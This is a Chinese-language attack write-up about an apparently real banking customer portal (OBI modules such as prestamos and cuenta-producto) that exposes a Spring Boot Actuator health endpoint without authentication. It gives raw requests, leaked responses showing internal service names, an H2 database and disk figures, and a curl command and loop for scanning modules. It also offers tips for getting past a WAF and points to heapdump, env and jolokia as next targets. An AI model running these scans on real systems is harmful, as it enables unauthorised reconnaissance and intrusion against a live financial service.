# OBI 模块 BFF Spring Boot Actuator health 匿名读通（精确路径 permitAll，多模块复现）

## 前置
- 目标为 OBI 系客户门户 SPA，模块 API 前缀 `/obi/<module>/api/`（已确认 prestamos、cuenta-producto 两个模块）
- 公网可达，无需任何 Cookie / Authorization / Token / 自定义头
- 本机若有 fake-ip/企业代理，curl 必须 `--noproxy '*'`；限速 ≥1s/请求

## Step 1 — 阳性请求（prestamos 模块）

```http
GET /obi/prestamos/api/actuator/health HTTP/1.1
Host: <SPA_HOST>
User-Agent: Mozilla/5.0
Accept: */*
```

实测响应（HTTP 200，`application/vnd.spring-boot.actuator.v3+json;charset=UTF-8`，457 字节）：

```json
{"status":"UP",
 "components":{
   "canalesService":{"status":"UP","details":{"Servicio Canales":" Disponible"}},
   "db":{"status":"UP","details":{"database":"H2","validationQuery":"isValid()"}},
   "diskSpace":{"status":"UP","details":{"total":257618325504,"free":151723294720,"threshold":10485760,"exists":true}},
   "livenessState":{"status":"UP"},
   "obiPrestamos":{"status":"200"},
   "ping":{"status":"UP"},
   "readinessState":{"status":"UP"}},
 "groups":["liveness","readiness"]}
```

判据（三条同时成立）：
1. 状态码 200，Content-Type 为 `application/vnd.spring-boot.actuator.v3+json`；
2. body 为 Actuator v3 JSON（有 `components` / `groups`）；
3. `components` 内出现内部依赖组件名（本例 `canalesService`、`obiPrestamos`）或 `db`、`diskSpace` 明细。

## Step 1b — 同模式在第二个模块复现（cuenta-producto）

```http
GET /obi/cuenta-producto/api/actuator/health HTTP/1.1
Host: <SPA_HOST>
```

```json
{"status":"UP",
 "components":{
   "bffObiCuentaProducto":{"status":"200"},
   "db":{"status":"UP","details":{"database":"H2"}},
   "refreshScope":{"status":"UP"}}}
```

意义：同一放行模式在至少两个 BFF 模块重复出现，排除单模块配置笔误；扫描时应逐模块打 health，命中一个不代表其余模块也放行，反之亦然。

## Step 2 — 阴性对照（证明白名单只放行 health 精确路径）

```http
GET /obi/prestamos/api/actuator HTTP/1.1
Host: <SPA_HOST>
```

```http
HTTP/1.1 401
Content-Type: application/json;charset=UTF-8
Content-Length: 138

{"estado":"Unauthorized","codigo":401,"tipo":"NEGOCIO","detalle":"Full authentication is required to access this resource"}
```

同批实测：
- `/obi/prestamos/api/actuator/env` → 401，138B，sha `1dfdc224...`（与上同体）
- `/obi/prestamos/api/actuator/health/`（带尾斜杠）→ 401
- `/obi/cuenta-producto/api/actuator/info` `/metrics` 等 → 401

结论：Spring Security 上下文级统一拦截，放行规则是 **health 精确路径**；对同一 BFF 继续枚举 env/heapdump/jolokia/metrics 无意义，应立即换模块或换目标。

## Step 3 — 单行复现命令

```bash
curl -sS --noproxy '*' -A "$ARTEX_UA" -D hdr -o body \
  -w '%{http_code} %{content_type} %{size_download}\n' \
  "https://<SPA_HOST>/obi/<module>/api/actuator/health"
jq . body
```

多模块扫描：

```bash
for m in prestamos cuenta-producto usuarios transferencias debin echeq referidos inversiones; do
  printf '%-16s ' "$m"
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
    "https://<SPA_HOST>/obi/$m/api/actuator/health"
done
```

## 信息价值
- `canalesService` + `Servicio Canales: Disponible` → 内部下游服务名与链路状态
- `obiPrestamos.status = 200` / `bffObiCuentaProducto.status = 200` → 该依赖的 HTTP 上游返回码（可作健康探针 oracle）
- `db.database = H2` → 生产 BFF 使用 H2（嵌入式/内存/文件库），后续数据面思路要相应调整
- `diskSpace.total/free` → 宿主机/容器磁盘容量与剩余
- `livenessState` / `readinessState` / `refreshScope` / `groups` → Spring Boot 2.3+/3.x 世代指纹

## 常见失败原因
| 现象 | 原因 / 处置 |
|---|---|
| 403 / 000 | 前置 WAF/nginx 拦截；按模块前缀剥离或换入口主机 |
| 200 但 body 是几十 KB HTML | 落到 SPA 兜底，路径未进后端 |
| 200 但只有 `{"status":"UP"}` | `management.endpoint.health.show-details=never`，仅能确认存在 |
| 401（任何后缀） | 该模块未放行 health；换下一个 `/obi/<module>` 再试 |
| 走代理得到异常 200/HTML | 加 `--noproxy '*'` 复测，排除代理页假阳性 |
| free 值两次不同 | 正常，磁盘剩余随时间变化；结构一致即可判定同一 BFF 家族 |